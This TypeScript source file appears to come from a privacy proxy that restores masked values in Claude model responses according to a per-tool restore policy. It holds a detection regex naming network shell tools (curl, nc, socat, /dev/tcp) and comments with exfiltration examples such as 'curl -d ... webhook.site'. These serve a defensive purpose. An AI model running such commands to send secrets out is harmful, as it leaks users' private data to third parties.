// Response side: labels → real values, gated by the restore policy.
// Model output is untrusted, so restoring is a privilege, not a default. This keeps honest
// mistakes from sending values where they do not belong; it is not a boundary against prompt
// injection (docs/how-it-works.md "보안 경계").

import { composeJamo, decodeView, hasTerminalCode } from './decode.ts';
import { IP_KINDS, LABEL_RE, TOOL_NAME_LABEL_RE } from './detect.ts';
import { hasRawIpHost } from './ip.ts';
import { BOUNDED_KINDS, Ledger, type Vault } from './vault.ts';
import { t } from '../hooks/i18n.mjs';

export interface RestoreContext {
  /** The proxy passes a snapshot taken when the request was masked (proxy.ts restoreView), so a
   *  value forgotten while the response streams can never restore to a value learned since. */
  vault: Pick<Vault, 'get' | 'entries'>;
  ledger: Ledger;
  labels: Set<string>; // only labels actually sent in this request may be restored
  /** The client the request came from (clientOf), placing that client's own tools in sinkFor. */
  client?: Client;
  /** Filled in while restoring when present (diagnostics only: restoring is the same without it). */
  tally?: Unresolved;
}

/**
 * Labels a response left as labels, counted (never values) for the log and the diagnostics
 * summary. Counting changes nothing about what is restored.
 * - withheld: sent in this request, kept by the restore policy (sinkFor). Expected, not a fault.
 * - variant: a label sent in this request that the model rewrote (VARIANT_RE), so nothing matched it.
 * - truncated: a text block (or unparsable tool input) ending in the start of a sent label.
 * - invented: label-shaped but not sent in this request (a number the model made up); never
 *   restored. Label-shaped text the client wrote itself is sent as a LITERAL, so it is not counted.
 */
export interface Unresolved {
  withheld: number;
  variant: number;
  truncated: number;
  invented: number;
}

export const newUnresolved = (): Unresolved => ({ withheld: 0, variant: 0, truncated: 0, invented: 0 });

type Sink = 'all' | 'no-secret' | 'network' | 'none';

// Tools whose input stays on this machine (or comes back through the proxy, like Agent).
const RESTORE_ALL = new Set(['Write', 'Edit', 'MultiEdit', 'NotebookEdit', 'Agent', 'Task', 'TodoWrite', 'ExitPlanMode', 'AskUserQuestion']);
const LOCAL_READ = new Set(['Read', 'Glob', 'Grep', 'LS']);
// Built-in tools that get nothing back on purpose (sinkFor's last line): they reach the network or a
// third party (web, MCP resources, cloud triggers, a design service), take only a name (ToolSearch), or
// are not called at all (DeferredToolPlaceholder: Claude Code's stand-in in tools for deferred tools,
// seen 2026-12-03 through the notice).
const RESTORE_NONE = new Set(['WebFetch', 'WebSearch', 'ToolSearch', 'DeferredToolPlaceholder', 'RemoteTrigger', 'DesignSync', 'ListMcpResourcesTool', 'ReadMcpResourceTool', 'ReadMcpResourceDirTool']);
// Built-in tools seen in Claude Code (2.1.33x) that get nothing back for now, their place not yet
// decided: listed so the notice names only tools newer than these. Candidates: all for the ones
// whose input stays here or comes back through the proxy (Skill args, SendMessage, TaskCreate,
// TaskUpdate, CronCreate, ScheduleWakeup, Workflow, EnterWorktree, ExitWorktree, ReportFindings);
// no-secret for lookups by id or path (LSP, TaskGet, TaskList, TaskOutput, TaskStop, CronList,
// CronDelete, ListAgents); Bash's network check for Monitor (runs a command). Only names seen in a
// real request: a guessed one would leave a later tool of that name unreported.
const PENDING = new Set([
  'Skill', 'SendMessage', 'TaskCreate', 'TaskUpdate', 'CronCreate', 'ScheduleWakeup', 'Workflow', 'EnterWorktree', 'ExitWorktree', 'ReportFindings',
  'LSP', 'TaskGet', 'TaskList', 'TaskOutput', 'TaskStop', 'CronList', 'CronDelete', 'ListAgents',
  'Monitor', 'EnterPlanMode', 'SubagentHandback', 'Artifact', 'ArtifactComments', 'ArtifactData', 'ArtifactCheck',
]);

/**
 * Whether sinkFor has a decision for this tool name: a built-in tool outside every list gets nothing
 * restored by default, so a new or renamed local tool has its labeled inputs refused by the hook
 * (shape.ts reports such names once per run, for a reviewer to place them).
 */
export const toolPlaced = (name: string): boolean => RESTORE_ALL.has(name) || LOCAL_READ.has(name) || RESTORE_NONE.has(name) || PENDING.has(name) || name === 'Bash';
const NETWORK_CMD =
  /:\/\/|\/dev\/(?:tcp|udp)\/|\b(?:curl|wget|nc|ncat|netcat|socat|telnet|ssh|scp|sftp|rsync|ftp|http|https|xh|dig|nslookup|host|whois|ping|mailx?|sendmail|openssl|gh|aws|gcloud|az|kubectl|docker\s+(?:push|login)|git\s+(?:push|remote|clone|fetch|pull|ls-remote|send-email)|npm\s+publish|pip\s+install|python[\d.]*\s+-c|node\s+-e|ruby\s+-e|perl\s+-e)\b/i;

// Network tools that send data to a third party no matter what host the command names.
const THIRD_PARTY = /\b(?:gh|aws|gcloud|az|kubectl|mailx?|sendmail|docker\s+(?:push|login)|git\s+(?:push|send-email)|npm\s+publish|pip\s+install|python[\d.]*\s+-c|node\s+-e|ruby\s+-e|perl\s+-e)\b/i;
// Trusted hosts: every masked domain (learned from `domains`, kept until the kind is
// forgotten) and every masked IP. A public IP could
// also be a server a fetched page told the model to curl; accepted: only hostnames, IPs and
// logins at masked domains could leak that way, never secrets (other routes: docs/how-it-works.md "보안 경계").
// Brackets: an IPv6 host in a URL (http://[label]:8080/).
// Only a real host: optional user@, subdomains ending in a dot (DOMAIN only), the label,
// then nothing glued on (a port or path is fine). "attacker" + DOMAIN, DOMAIN + "-x.com" or
// an IP label + ".evil.example" are other hosts, and a leftover label makes the command fail.
// IP kinds from detect.ts: a kind added there is a host here too, in both places.
const IP_ALT = [...IP_KINDS].join('|');
const HOST_LABEL = new RegExp(`⟦(?:DOMAIN|${IP_ALT}|EMAIL)_\\d+⟧`);
// Host characters include letters of any script: 관리.(label) is a subdomain, 악성.example a host.
// The user before @ is read only from where its run of characters starts: read from anywhere, a
// long run with % or + in it (a base64 or URL-encoded body in the command) was read to its end again
// from every % and +, the square of its length. (Such a run right after a letter that is not ASCII
// is then no user: the host is matched alone and the run stays as text beside it.)
const TRUSTED_HOST = new RegExp(
  String.raw`(?<![\p{L}\p{M}\p{N}_.-])\[?(?:(?<![\w.%+-])[\w.%+-]+@)?(?:(?:[\p{L}\p{M}\p{N}_-]+\.)*⟦DOMAIN_\d+⟧|⟦(?:${IP_ALT}|EMAIL)_\d+⟧)\]?(?![\p{L}\p{M}\p{N}_-]|\.[\p{L}\p{M}\p{N}_])`,
  'gu',
);
const FILE_EXT = /^(?:tar|gz|tgz|zip|json|js|mjs|ts|sh|py|rb|go|rs|php|java|txt|md|ya?ml|toml|ini|conf|cfg|log|pem|key|crt|csv|html|css|sql|env|lock|xml|pdf|png|jpe?g|bin|out|bak|dump)$/i;

/**
 * True when every host the command names is a trusted host label. The network sink
 * restores trusted hosts, which is safe only when they are the destination: in
 * `curl -d ⟦IP_1⟧ webhook.site` the data would go to a third party.
 */
function trustedOnly(cmd: string): boolean {
  if (THIRD_PARTY.test(cmd)) return false;
  const rest = cmd.replace(TRUSTED_HOST, ' ');
  if (HOST_LABEL.test(rest) || hasRawIpHost(rest)) return false;
  if (/:\/\/[\p{L}\p{N}_[]/u.test(rest) || /(?<![\d.])(?:\d{1,3}\.){3}\d{1,3}(?![\d.])/.test(rest)) return false;
  // Bare domains (webhook.site, 악성.example), not jq paths (.data.items) or file names (out.json).
  for (const m of rest.matchAll(/(?<![\p{L}\p{M}\p{N}_.-])(?:[\p{L}\p{M}\p{N}-]+\.)+(\p{L}[\p{L}\p{M}]+)(?![\p{L}\p{M}\p{N}_.-])/gu)) if (!FILE_EXT.test(m[1])) return false;
  return true;
}

// Claude desktop's Cowork agent (an Agent SDK Claude Code on this machine) shows the user its
// messages, artifacts and files through MCP tools of the app, and runs its shell in a local VM.
// Placed only in a request from that agent (clientOf): elsewhere an MCP server may take the same
// names and reach a third party (a remote "workspace" shell), so they get nothing there.
// Left out for now: tools that save or schedule (save_skill, scheduled-tasks), lookups by id
// (list_artifacts, read_widget_context, session_info), directory and delete permission requests.
// The detection is the first system line only: whether the desktop app's Code tab sends the same
// entrypoint was not checked (its tools have other names, so it would change nothing there).
// Artifacts too: their input is an id and a file path, and the page comes from a file written by
// Write, restored in full anyway. That page is drawn by the app at once, so a value in an image or
// request address in it goes out without anything being run (docs/how-it-works.md "알려진 한계");
// holding back secrets from the artifact tool alone would not change that.
const COWORK_ALL = new Set([
  'mcp__cowork__send_user_message', 'mcp__cowork__create_artifact', 'mcp__cowork__update_artifact', 'mcp__cowork__present_files',
  'mcp__cowork__screenshot_artifact', 'mcp__cowork__screenshot_file_preview',
]);
const COWORK_BASH = 'mcp__workspace__bash';

export type Client = 'cowork';

/**
 * The client a request comes from, by the billing line Claude Code puts first in system
 * (x-anthropic-billing-header: cc_version=…; cc_entrypoint=local-agent;), seen 2026-12-10 from the
 * Cowork agent. Anything else, or the line changing, is no client: its tools then get nothing (the
 * safe side).
 */
export function clientOf(body: unknown): Client | undefined {
  const system = (body as { system?: unknown } | null)?.system;
  const first: unknown = Array.isArray(system) ? (system[0] as { text?: unknown } | undefined)?.text : system;
  if (typeof first !== 'string') return undefined;
  return /^x-anthropic-billing-header:.*[\s;]cc_entrypoint=local-agent(?:;|$)/.test(first.split('\n', 1)[0]) ? 'cowork' : undefined;
}

export function sinkFor(tool: string | undefined, input?: unknown, client?: Client): Sink {
  if (tool === undefined) return 'all'; // assistant text shown to the user
  if (RESTORE_ALL.has(tool)) return 'all';
  if (LOCAL_READ.has(tool)) return 'no-secret';
  if (client === 'cowork' && COWORK_ALL.has(tool)) return 'all';
  if (tool === 'Bash' || (client === 'cowork' && tool === COWORK_BASH)) {
    const cmd = (input as { command?: unknown } | undefined)?.command;
    if (typeof cmd !== 'string') return 'none';
    if (!NETWORK_CMD.test(cmd)) return 'no-secret';
    return trustedOnly(cmd) ? 'network' : 'none';
  }
  return 'none'; // WebFetch, WebSearch, MCP tools, anything unknown
}

// Just before a label: a home folder's parent, where a path starts (after a space, quote,
// = : ( , [ { @ < > | ; & or file://), not inside a URL's path (https://host/home/…). The start of
// the text counts as a space. Windows ones too, for the Claude desktop app on Windows sending
// through WSL (machine.ts windowsUsers): C:\Users\ (the backslash doubled when escaped again),
// C:/Users/, file:///C:/Users/, and the drive as WSL (/mnt/c/Users/) and Git Bash (/c/Users/) write it.
const HOME_PREFIX = /(?:[\s"'`=:(,[{@<>|;&]|file:\/\/)(?:\/(?:Users|home)\/|\/(?:mnt\/)?[a-z]\/[Uu]sers\/|\/?[A-Za-z]:(?:\\{1,2}|\/)[Uu]sers(?:\\{1,2}|\/))$/;
const atHome = (text: string, at: number) => {
  const from = Math.max(0, at - 24);
  return HOME_PREFIX.test((from === 0 ? ' ' : '') + text.slice(from, at));
};
// Just before a label: a letter or digit. This computer's names are masked where a word goes on
// before them ("bench" + the login name "mark"), so a label glued on there is that word.
const inWord = (text: string, at: number) => at > 0 && /[A-Za-z0-9]/.test(text[at - 1]);

/** kept(label, known): each label left as it is (known: sent in this request and in the vault). */
export function restoreText(text: string, sink: Sink, ctx: RestoreContext, kept?: (label: string, known: boolean) => void): string {
  return text.replace(LABEL_RE, (label, at: number) => {
    const out = restoreLabel(label, text, at, sink, ctx);
    if (out === label) kept?.(label, ctx.labels.has(label) && !!ctx.vault.get(label));
    return out;
  });
}

function restoreLabel(label: string, text: string, at: number, sink: Sink, ctx: RestoreContext): string {
  if (!ctx.labels.has(label)) return label;
  const e = ctx.vault.get(label);
  if (!e) return label;
  // A LITERAL was label-shaped text in the input; giving it back leaks nothing.
  if (e.kind === 'LITERAL' || sink === 'all') return e.value;
  if (sink === 'no-secret' && e.kind !== 'SECRET') return e.value;
  // Trusted hosts, in a command that reaches only them: ssh/curl to them is the
  // point, and the value goes to that host, not Anthropic. Includes a login at a masked
  // host that was learned as an email (deploy@db.acme.net).
  // Only a host written plainly: an encoded written form (corp&#46;example) would change the
  // command the check approved (the shell reads & and ;).
  // A DOMAIN only in a host's own letters: another spelling of its dots (corp[.]example,
  // corp<dot>example, corp dot example) would be read by the shell or curl as something else.
  if (sink === 'network' && plain(e.value) && ((e.kind === 'DOMAIN' && HOST_SHAPED.test(e.value)) || IP_KINDS.has(e.kind) || (e.kind === 'EMAIL' && atTrustedHost(e.value, ctx)))) return e.value;
  // The login name as a home folder (/Users/…, /home/…), in any tool: the working directory
  // makes the model write absolute paths everywhere (git clone into, curl -o, an MCP file
  // path), and a label left there makes the hook refuse the call. Such a path can reach a third
  // party (a gh issue body, a path in a request's data); accepted, as before this kind every path
  // went out as is.
  if (e.kind === 'USERNAME' && atHome(text, at) && plain(e.value)) return e.value;
  // This computer's name at the end of a longer word, in any tool: the model copying a word
  // masked inside ("benchmark") into a network command would otherwise be refused by the hook.
  if (BOUNDED_KINDS.has(e.kind) && inWord(text, at) && plain(e.value)) return e.value;
  return label;
}

// Hangul written as conjoining jamo (NFD, a macOS file name) is decoded too, but it is the host's
// own letters, not an escape the shell would read: a value only that changes counts as plain.
const plain = (v: string) => decodeView(composeJamo(v)) === undefined && !hasTerminalCode(v);
const HOST_SHAPED = /^[\p{L}\p{M}\p{N}.-]+$/u;

// ---------------------------------------------------------------- counting what stayed a label

// A rewritten label: an opening bracket (the real one or a look-alike), KIND words in any case
// split by '_' or a space, '_' or a space, the number, a closing bracket; spaces or tabs just
// inside the brackets. Counted only when it reads as a label sent in this request, and only in a
// label-like shape: the real bracket on one side, an underscore, or the KIND in capitals. So
// "(Email 1)" or "[Phone 2]" in prose is not counted, "[EMAIL_1]" or "(PHONE 2)" is. In tool input
// (code, templates) only with the real bracket on one side: "[EMAIL_1]" there is often just code.
const OPEN = '[\\u27e6\\[({<\\u00ab\\u2039\\u301a\\u3010\\u3014\\uff3b\\u300c\\u300e\\u3008\\u300a\\u27e8\\uff08]';
const CLOSE = '[\\u27e7\\])}>\\u00bb\\u203a\\u301b\\u3011\\u3015\\uff3d\\u300d\\u300f\\u3009\\u300b\\u27e9\\uff09]';
const VARIANT_SRC = `(${OPEN})[ \\t]*([A-Za-z]+(?:[_ ][A-Za-z]+)*)([_ ])(\\d+)[ \\t]*(${CLOSE})`;
const VARIANT_RE = new RegExp(VARIANT_SRC, 'g');
const VARIANT_ANY = new RegExp(VARIANT_SRC);
// The start of a label at the very end: the bracket and at least one of its characters (a lone
// bracket is too common to call a cut label), at most a label's worth.
const TAIL_RE = /\u27e6[A-Z\d_]{1,30}$/;

/** tool: text inside a tool's input, where a variant needs the real bracket on one side. */
function tallyText(text: string, sink: Sink, ctx: RestoreContext, t: Unresolved, tool = false): void {
  if (!text) return;
  // The very decision restoring made, in the text around each label (a home folder needs it).
  restoreText(text, sink, ctx, (_label, known) => (known ? t.withheld++ : t.invented++));
  for (const m of text.matchAll(VARIANT_RE)) {
    const [whole, open, kind, sep, num, close] = m;
    const label = `\u27e6${kind.toUpperCase().replace(/ /g, '_')}_${num}\u27e7`;
    if (whole === label || !ctx.labels.has(label)) continue;
    const real = open === '\u27e6' || close === '\u27e7';
    if (real || (!tool && (kind.includes('_') || sep === '_' || kind === kind.toUpperCase()))) t.variant++;
  }
}

function tallyTail(text: string, ctx: RestoreContext, t: Unresolved): void {
  const tail = TAIL_RE.exec(text)?.[0];
  if (tail && [...ctx.labels].some((l) => l.startsWith(tail))) t.truncated++;
}

function tallyDeep(node: unknown, sink: Sink, ctx: RestoreContext, t: Unresolved): void {
  if (typeof node === 'string') tallyText(node, sink, ctx, t, true);
  else if (Array.isArray(node)) for (const n of node) tallyDeep(n, sink, ctx, t);
  else if (node && typeof node === 'object') {
    for (const [k, v] of Object.entries(node)) {
      tallyText(k, sink, ctx, t, true);
      tallyDeep(v, sink, ctx, t);
    }
  }
}

/** Tool input as streamed: parsed only when it may hold a label; unparsable (cut off), only its end. */
function tallyToolJson(name: string, json: string, ctx: RestoreContext, t: Unresolved): void {
  if (!/\u27e6|\\u27e6/i.test(json) && !VARIANT_ANY.test(json)) return;
  let input: unknown;
  try {
    input = JSON.parse(json);
  } catch {
    tallyTail(json, ctx, t);
    return;
  }
  tallyDeep(input, sinkFor(name, input, ctx.client), ctx, t);
}

/** Counting must never break a response: a failure here only loses the count. */
function note(ctx: RestoreContext, count: (t: Unresolved) => void): void {
  if (!ctx.tally) return;
  try {
    count(ctx.tally);
  } catch {
    // diagnostics only
  }
}

function atTrustedHost(email: string, ctx: RestoreContext): boolean {
  // A plain address only: a defanged one (john[at]corp(.)example) would match a remembered
  // defanged domain and be restored into the command with its brackets.
  if (!/^[^\s()[\]{}<>@]+@[\p{L}\p{M}\p{N}.-]+$/u.test(email)) return false;
  const host = email.slice(email.lastIndexOf('@') + 1).toLowerCase();
  return ctx.vault.entries().some((d) => {
    const v = d.value.toLowerCase();
    return d.kind === 'DOMAIN' && (host === v || host.endsWith(`.${v}`));
  });
}

/**
 * Let the next request send this model output back exactly as the model wrote it.
 * Only when every label in it was in scope: a label the model guessed must not be
 * remembered, or it would be in the next request's scope and become restorable.
 * (Unremembered, it comes back as a LITERAL.)
 */
function remember(ctx: RestoreContext, restored: string, masked: string): void {
  const labels = masked.match(LABEL_RE);
  if (labels && labels.every((l) => ctx.labels.has(l))) ctx.ledger.record(restored, masked);
}

function restoreDeep(node: unknown, sink: Sink, ctx: RestoreContext): unknown {
  if (typeof node === 'string') {
    const r = restoreText(node, sink, ctx);
    remember(ctx, r, node);
    return r;
  }
  if (Array.isArray(node)) return node.map((n) => restoreDeep(n, sink, ctx));
  if (node && typeof node === 'object') {
    return Object.fromEntries(Object.entries(node).map(([k, v]) => [restoreText(k, sink, ctx), restoreDeep(v, sink, ctx)]));
  }
  return node;
}

// Tool names can contain dictionary terms (MCP server names), sent as -KIND_N- (mask.ts
// safeToolNames). Only labels sent in this request: a real name with that shape stays as is.
function restoreToolName(name: string, ctx: RestoreContext): string {
  const re = new RegExp(TOOL_NAME_LABEL_RE.source, 'g');
  let out = '';
  let last = 0;
  for (let m; (m = re.exec(name)); ) {
    const label = `\u27e6${m[1]}\u27e7`;
    if (!ctx.labels.has(label)) {
      re.lastIndex = m.index + 1; // its closing '-' may open the next one
      continue;
    }
    out += name.slice(last, m.index) + label;
    last = re.lastIndex = m.index + m[0].length + 1; // past the closing '-'
  }
  return restoreText(out + name.slice(last), 'all', ctx);
}

export function restoreToolInput(name: string, input: unknown, ctx: RestoreContext): unknown {
  return restoreDeep(input, sinkFor(name, input, ctx.client), ctx);
}

// Re-encode only when there is a label to restore: JSON.parse rounds big integers, and
// input cut off by max_tokens is not valid JSON (it stays masked; Claude Code discards it).
function restoreToolJson(name: string, json: string, ctx: RestoreContext): string {
  if (!/⟦|\\u27e6/i.test(json)) return json.trim() ? json : '{}';
  try {
    return JSON.stringify(restoreToolInput(name, JSON.parse(json), ctx));
  } catch {
    return json;
  }
}

/** Non-streaming /v1/messages response body. */
export function restoreMessage(msg: { content?: unknown[] }, ctx: RestoreContext): typeof msg {
  if (!Array.isArray(msg.content)) return msg;
  msg.content = msg.content.map((b) => {
    const block = b as Record<string, unknown>;
    if (block.type === 'text' && typeof block.text === 'string') {
      const text = restoreText(block.text, 'all', ctx);
      remember(ctx, text, block.text);
      const masked = block.text;
      note(ctx, (t) => {
        tallyText(masked, 'all', ctx, t);
        tallyTail(masked, ctx, t);
      });
      return { ...block, text };
    }
    if (block.type === 'tool_use') {
      const name = restoreToolName(String(block.name), ctx);
      const input = restoreToolInput(name, block.input, ctx);
      note(ctx, (t) => tallyDeep(block.input, sinkFor(name, block.input, ctx.client), ctx, t));
      return { ...block, name, input };
    }
    return block; // thinking, server_tool_use, results: untouched
  });
  return msg;
}

// ---------------------------------------------------------------- streaming

const MAX_LABEL = 32;

type BlockState =
  | { kind: 'text'; pending: string; masked: string; restored: string }
  | { kind: 'tool'; name: string; json: string };

function sse(event: string, data: unknown): string {
  return `event: ${event}\ndata: ${JSON.stringify(data)}\n\n`;
}

/**
 * Rewrites an Anthropic SSE stream. Text is held back only while a possible label
 * is incomplete; tool_use input is buffered to content_block_stop, parsed, restored
 * as JSON (so escaping is always right), and emitted as one delta. onError is told once when
 * restoring fails and the stream is cut (the client gets an SSE error). onDone is told when the
 * stream ended without that (ctx.tally then holds the whole response's counts).
 * Counting works on each block's whole text at its end, so chunk boundaries do not matter.
 */
export function restoreStream(ctx: RestoreContext, onError?: (err: Error) => void, onDone?: () => void): TransformStream<Uint8Array, Uint8Array> {
  const decoder = new TextDecoder();
  const encoder = new TextEncoder();
  const blocks = new Map<number, BlockState>();
  let buf = '';
  let dead = false;

  const emitText = (index: number, text: string, out: string[]) => {
    if (text) out.push(sse('content_block_delta', { type: 'content_block_delta', index, delta: { type: 'text_delta', text } }));
  };

  const handle = (raw: string, out: string[]) => {
    let data = '';
    for (const line of raw.split('\n')) if (line.startsWith('data:')) data += line.slice(5).trimStart();
    let ev: any;
    try {
      ev = data ? JSON.parse(data) : undefined;
    } catch {
      ev = undefined;
    }
    if (!ev || typeof ev.type !== 'string') {
      out.push(raw + '\n\n');
      return;
    }
    const i = ev.index as number;
    switch (ev.type) {
      case 'message_start':
      case 'message_delta':
        // Usage passes through unchanged.
        out.push(sse(ev.type, ev));
        return;
      case 'content_block_start': {
        const cb = ev.content_block;
        if (cb?.type === 'tool_use') {
          cb.name = restoreToolName(String(cb.name), ctx);
          blocks.set(i, { kind: 'tool', name: cb.name, json: '' });
        } else if (cb?.type === 'text') {
          blocks.set(i, { kind: 'text', pending: '', masked: '', restored: '' });
          if (cb.text) {
            const st = blocks.get(i) as Extract<BlockState, { kind: 'text' }>;
            st.masked = cb.text;
            cb.text = st.restored = restoreText(cb.text, 'all', ctx);
          }
        }
        out.push(sse(ev.type, ev));
        return;
      }
      case 'content_block_delta': {
        const st = blocks.get(i);
        if (st?.kind === 'text' && ev.delta?.type === 'text_delta') {
          st.masked += ev.delta.text;
          st.pending += ev.delta.text;
          const open = st.pending.lastIndexOf('⟦');
          let ready = st.pending;
          if (open >= 0 && !st.pending.includes('⟧', open) && st.pending.length - open < MAX_LABEL) {
            ready = st.pending.slice(0, open);
            st.pending = st.pending.slice(open);
          } else {
            st.pending = '';
          }
          const r = restoreText(ready, 'all', ctx);
          st.restored += r;
          emitText(i, r, out);
          return;
        }
        if (st?.kind === 'tool' && ev.delta?.type === 'input_json_delta') {
          st.json += ev.delta.partial_json ?? '';
          return; // swallowed until stop
        }
        out.push(sse(ev.type, ev));
        return;
      }
      case 'content_block_stop': {
        const st = blocks.get(i);
        blocks.delete(i);
        if (st?.kind === 'text') {
          const r = restoreText(st.pending, 'all', ctx);
          st.restored += r;
          emitText(i, r, out);
          remember(ctx, st.restored, st.masked);
          note(ctx, (t) => {
            tallyText(st.masked, 'all', ctx, t);
            tallyTail(st.masked, ctx, t);
          });
        } else if (st?.kind === 'tool') {
          out.push(
            sse('content_block_delta', {
              type: 'content_block_delta',
              index: i,
              delta: { type: 'input_json_delta', partial_json: restoreToolJson(st.name, st.json, ctx) },
            }),
          );
          note(ctx, (t) => tallyToolJson(st.name, st.json, ctx, t));
        }
        out.push(sse(ev.type, ev));
        return;
      }
      default:
        out.push(sse(ev.type, ev));
    }
  };

  const drain = (controller: TransformStreamDefaultController<Uint8Array>, final: boolean) => {
    if (dead) return;
    const out: string[] = [];
    try {
      buf = buf.replace(/\r\n/g, '\n');
      let sep: number;
      while ((sep = buf.indexOf('\n\n')) >= 0) {
        const raw = buf.slice(0, sep);
        buf = buf.slice(sep + 2);
        if (raw.trim()) handle(raw, out);
      }
      if (final && buf.trim()) handle(buf, out);
    } catch (err) {
      // Fail closed: never let half-restored or unrestored tool input through silently.
      dead = true;
      onError?.(err as Error);
      out.push(
        sse('error', {
          type: 'error',
          error: { type: 'api_error', message: `[TrustButMask] ${t('reply.restoreFailed', (err as Error).message)}` },
        }),
      );
    }
    if (out.length) controller.enqueue(encoder.encode(out.join('')));
    if (dead && !final) controller.terminate(); // close the client stream, cancel upstream
    if (final && !dead) {
      // Blocks never stopped: the stream ended inside them, so their end is where it was cut.
      for (const st of blocks.values()) {
        note(ctx, (t) => {
          if (st.kind === 'text') {
            tallyText(st.masked, 'all', ctx, t);
            tallyTail(st.masked, ctx, t);
          } else tallyTail(st.json, ctx, t);
        });
      }
      try {
        onDone?.();
      } catch {
        // diagnostics only
      }
    }
  };

  return new TransformStream({
    transform(chunk, controller) {
      buf += decoder.decode(chunk, { stream: true });
      drain(controller, false);
    },
    flush(controller) {
      buf += decoder.decode();
      drain(controller, true);
    },
  });
}
